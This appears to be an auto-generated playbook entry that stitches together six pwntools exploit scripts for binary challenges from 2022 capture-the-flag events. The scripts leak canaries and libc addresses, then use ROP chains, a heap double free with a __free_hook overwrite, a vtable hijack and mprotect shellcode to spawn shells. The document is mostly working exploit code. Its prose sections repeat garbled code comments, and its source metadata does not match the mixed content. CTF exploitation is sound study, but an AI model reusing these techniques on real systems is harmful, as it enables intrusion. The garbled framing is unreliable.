# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B1E75377C7E33907`
> Repository: nobodyisnobody/write-ups
> Original path: GDG.Algiers.CTF.2022/pwn/Faster.Python/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/GDG.Algiers.CTF.2022/pwn/Faster.Python/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** GDG.Algiers.CTF.2022
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 size pass as negative number and conversion to bytes in python with cb = CBytes(size) , permits to pass size > 0x50 so we leak canary first

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 size pass as negative number and conversion to bytes in python with cb = CBytes(size) , permits to pass size > 0x50 so we leak canary first

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 size pass as negative number and conversion to bytes in python with cb = CBytes(size) , permits to pass size > 0x50 so we leak canary first

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

# shortcuts
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./python3.10')

host, port = "pwn.chal.ctf.gdgalgiers.com", "1403"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

# size pass as negative number and conversion to bytes in python with cb = CBytes(size) , permits to pass size > 0x50
# so we leak canary first
sla('size: ', '-167')
sa('bytes: ', 'A'*0x59)
p.recvuntil('A'*0x59,drop=True)
canary = u64(b'\x00'+p.recv(7))
print('canary = '+hex(canary))
sla('[y/n] ', 'n')
sa('bytes: ', 'A'*0x58+b'\x00')
sla('[y/n] ', 'y')

# then we leak .bss value of cext (needed for not crashing)
sla('Choice: ', '1')
sla('size: ', '-152')
sa('bytes: ', 'A'*0x68)
p.recvuntil('A'*0x68,drop=True)
cext = u64(p.recvuntil('\n',drop=True).ljust(8,b'\x00')) - 0x21530
print('cext base = '+hex(cext))
sla('[y/n] ', 'n')
payload = 'A'*0x58+p64(canary)+p64(0)
sa('bytes: ', payload)
sla('[y/n] ', 'y')

# we leak the heap values too
sla('Choice: ', '1')
sla('size: ', '-144')
sa('bytes: ', 'A'*0x70)
p.recvuntil('A'*0x70,drop=True)
heap = u64(p.recvuntil('\n',drop=True).ljust(8,b'\x00'))
print('heap = '+hex(heap))
sla('[y/n] ', 'n')
payload = 'A'*0x58+p64(canary)+p64(0)+p64(cext+0x21530)
sa('bytes: ', payload)
sla('[y/n] ', 'y')

# now we leak return address, to calculate exe base
sla('Choice: ', '1')
sla('size: ', '-104')
sa('bytes: ', 'A'*0x98)
p.recvuntil('A'*0x98,drop=True)
leak = u64(p.recvuntil('\n',drop=True).ljust(8,b'\x00'))
print('leak = '+hex(leak))
exe.address = leak - 0x1846b8
print('prog base = '+hex(exe.address))
sla('[y/n] ', 'n')
payload = 'A'*0x58+p64(canary)+p64(0)+p64(cext+0x21530)+p64(heap)*2 + p64(cext+0x21530)+p64(0)*2
sa('bytes: ', payload)
sla('[y/n] ', 'y')

# then we send a rop that execute system('sh')
sla('Choice: ', '1')
sla('size: ', '-72')
rop = ROP(exe)
ret = rop.find_gadget(['ret'])[0]
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
payload = 'A'*0x58+p64(canary)+p64(0)+p64(cext+0x21530)+p64(heap)*2 + p64(cext+0x21530)+p64(0)*2
payload += p64(ret)+p64(pop_rdi)+p64(exe.address+0x310abf)+p64(exe.sym['system'])
sa('bytes: ', payload)
sla('[y/n] ', 'y')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
import ctypes

context.update(arch="amd64", os="linux")
context.log_level = 'info'

# shortcuts
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./mind-games')
libc = ELF('./lib/libc.so.6')
rop = ROP(exe)

host, port = "pwn.chal.ctf.gdgalgiers.com", "1404"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

LIBC = ctypes.cdll.LoadLibrary('/lib/x86_64-linux-gnu/libc.so.6')
LIBC.srand(LIBC.time(0))

bss = 0x404a00

pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
leave_ret = rop.find_gadget(['leave', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]
pop_rsi = 0x00000000004014c1 # pop rsi ; pop r15 ; ret

# dump printf got entry, and read second stage payload on .bss with scanf("%s", bss)
p.sendlineafter('mind? ', str(LIBC.rand()).ljust(0x30,'.')+p64(bss) +p64(pop_rdi)+p64(exe.got['printf'])+p64(exe.sym['puts'])+p64(pop_rdi)+p64(0x403049)+p64(pop_rsi)+p64(bss)+p64(0xdeadbeef)+p64(ret)+p64(exe.sym['__isoc99_scanf'])+p64(leave_ret)  )

if args.REMOTE:
  p.recvuntil('!\n', drop=True)
else:
  p.recvuntil('\n\n', drop=True)

# calculate libc base from printf got entry leak
libc.address = u64(p.recvuntil('\n', drop=True).ljust(8,b'\x00')) - libc.sym['printf']
print('libc base = '+hex(libc.address))

# execute system('/bin/sh')
payload2 = '/bin/sh\x00'
payload2 += p64(pop_rdi)+p64(bss)+p64(ret)+p64(libc.sym['system'])
p.sendline(payload2)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 rop = ROP(exe)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

# shortcuts
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./chall')
libc = ELF('./libc.so.6')
#rop = ROP(exe)

host, port = "pwn.chal.ctf.gdgalgiers.com", "1405"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

def a(size,data):
  sla('option: ', '1')
  sla('Size: ', str(size))
  sa('content: ', data)

def show(idx):
  sla('option: ', '4')
  sla('Index: ', str(idx))

def d(idx):
  sla('option: ', '2')
  sla('index: ', str(idx))

# leak libc stdout address
show(-6)
p.recvuntil('0x', drop=True)
libc.address =  int(p.recv(12),16) - libc.sym['_IO_2_1_stdout_']
print('libc base = '+hex(libc.address))

# leak .bss address
show(-9)
p.recvuntil('0x', drop=True)
exe.address =  int(p.recv(12),16) - 0x4008
print('prog base = '+hex(exe.address))

a(0x28,'A')     # 0
show(0)
p.recvuntil('0x', drop=True)
heap =  int(p.recv(12),16) - 0x260
print('heap base = '+hex(heap))

# use null bye overflow to make 0x118 chunk goes in 0x20 tcache when freed
a(0x118,'B')     # 1
a(0x18,'C')     #2  # will keep this one for double free in fastbin
d(0)
d(3)
d(3)
a(0x28,'A'*0x28)
d(1)

# do it again 6 times to fill 0x20 tcache line
for i in range(6):
  a(0x28,'A')     # 0
  a(0x118,'B')     # 1
  d(0)
  d(3)
  a(0x28,'A'*0x28)
  d(1)

# do again a free on the 0x118 chunk to make it goes in fastbin (need to edit metada to pass)
a(0x28,'A')
a(0x118,p64(0xdeadbeef)+p64(heap+0x10)+p64(0)+p64(0x20))
d(0)
d(3)
a(0x28,'A'*0x28)

# do the double free in fastbin
d(2)
a(0x28,'/bin/sh\x00')	# 0
d(1)
a(0x28,'/bin/sh\x00')   # 0
d(2)

# now empty the 0x20 tcache line
for i in range(7):
  a(0x18,'/bin/sh\x00')
  d(3)

# overwrite __free_hook with system
a(0x18,p64(libc.sym['__free_hook']))
d(3)
a(0x18,'/bin/sh\x00')
a(0x18,p64(libc.sym['system']))
a(0x18,p64(libc.sym['system']))
# enjoy shell
d(0)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("./xor_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

# shortcuts
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "pwn.chal.ctf.gdgalgiers.com", "1400"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

# write 'y' for early exit of input_size, and set size to 0x200
payload = 'y'*0x98+p64(0x200)
sla('name: ', payload)

# leak stack
sla('Choice: ', '4')
buff = p.recvuntil('Current',drop=True)
canary = u64(buff[0x60:0x68])
print('canary = '+hex(canary))
libc.address = u64(buff[0x90:0x98]) - 0x29d90
print('libc base = '+hex(libc.address))

rop = ROP(libc)
ret = rop.find_gadget(['ret'])[0]
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]

# write payload to stack
payload = 'A'*0x58+p64(canary)+p64(0xdeadbeef)
payload += p64(ret)+p64(pop_rdi)+p64(next(libc.search('/bin/sh')))+p64(libc.sym['system'])
sla('Choice: ','1')
sla('bytes: ', payload)

# return to ROP
sla('Choice: ','0')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="i386", os="linux")
context.log_level = 'info'

# shortcuts
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

exe = ELF('./placemat/placemat')
libc = ELF('./libc.so.6')
#rop = ROP(exe)

host, port = "flu.xxx", "11701"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

player1 = b'A'*1
player2 = b'B'*20

p.sendlineafter(b'3 Exit\n', b'1')
p.sendlineafter(b'(h)uman? ', b'H')
p.sendlineafter(b'Player 1: ', player1)
p.sendlineafter(b'Player 2: ', player2)

# Get leak
p.recvuntil(player2)
stack = int(p.recv(4)[::-1].hex(), 16)
info("Stack: %s" % hex(stack))

# Play dummy round
sla(b'(e.g. A3): ', b'A1')
sla(b'(e.g. A3): ', b'B1')
sla(b'(e.g. A3): ', b'A2')
sla(b'(e.g. A3): ', b'B2')
sla(b'(e.g. A3): ', b'A3')

# Setup vtable hijack
fake_vtable = stack-8  # Points to upcoming player1
info("Fake vtable: %s" % hex(fake_vtable))

pop_ebp = 0x080497f3 # pop ebp ; ret
pop_edi_ebp = 0x0804a460

# read next payload via scanf('%s', stack)
player1 = p32(0x804b226) #  system('/bin/sh')
payload4 = p32(libc.sym['system'])+p32(libc.sym['exit'])+p32(next(libc.search(b'/bin/sh')))
sl(payload4)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("setup_patched")
libc = ELF("./libc-2.34.so")
ld = ELF("./ld-2.34.so")

# shortcuts
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "challs.ctf.sekai.team", "4002"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

sla('> ', '1')
sa('to: ', 'A'*0x08)

sla('> ', '1')
libc.address = u64(rcu('A'*0x8, '\x1b\x5b\x30').ljust(8,b'\x00')) - 0xed957 # - 0x22aacd
print('libc base = '+hex(libc.address))

#pause()

rop = ROP(libc)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
pop_rsi = rop.find_gadget(['pop rsi', 'ret'])[0]
pop_rdx = rop.find_gadget(['pop rdx', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]

pop_rsp = libc.address + 0x0000000000039762 # pop rsp ; ret
leave = libc.address + 0x000000000005a1ac # leave ; ret
xor_edi_edi_syscall = libc.address + 0x000000000011d3a0 # xor edi, edi; syscall; cmp rax, -0x1000; ja 0x11d3b0; ret;

buff = (libc.address - 0x3000)

# to reach ourserve on stack, then download shellcode that will be put in tls-storage at libc.base - 0x3000 (rwx zone now)
payload2 = p64(ret)*(0x21e0>>3)
payload2 += p64(pop_rdi)+p64(buff)+p64(pop_rsi)+p64(0x1000)+p64(pop_rdx)+p64(7)+p64(libc.sym['mprotect'])+p64(pop_rdi)+p64(buff)+p64(libc.sym['gets'])+p64(buff)

# pivot on second rop
payload = p64(libc.address - 0x2898)+'A'*0x50 + p64(buff)
payload += p64(pop_rdx)+p64(len(payload2))+p64(xor_edi_edi_syscall)

print('payload size = '+str(len(payload)))
print(hexdump(payload))

sa('\x3a\x20\x1b\x5b\x30\x6d\x1b\x5b\x30\x3b\x33\x36\x6d', payload)

sa('Data: ', 'A'*8)

p.send(payload2)

shellcode = asm('''
// int 3
mov rax,0xc0
mov rbx,0x40000
mov rcx,0x1000
mov rdx,7
mov rsi,34
mov rdi,0
int 0x80

mov rcx,%s
mov rdi,rax
call rcx

// open
mov rax,5
mov rbx,0x40000
mov rcx,0
int 0x80

// read
mov rdi,rax
mov rsi,0x40000
mov rdx,128
xor eax,eax
syscall

// write
mov rdx,rax
mov rdi,1
mov eax,1
syscall

''' % (libc.sym['gets']) )

sl(shellcode)

# send shellcode the filename to read
if args.REMOTE:
  sl('/home/user/85c6ead8489c814ccc024c7054edf8e4.txt\x00')
else:
  sl('./flag.txt')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `GDG.Algiers.CTF.2022/pwn/Faster.Python/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/GDG.Algiers.CTF.2022/pwn/Faster.Python/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/GDG.Algiers.CTF.2022/pwn/Mind.Games/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/GDG.Algiers.CTF.2022/pwn/Notes.keeper/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/GDG.Algiers.CTF.2022/pwn/XOR/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Hack.lu.CTF.2022/pwn/placemat/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/SekaiCTF.2022/pwn/Hello.world.setup/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
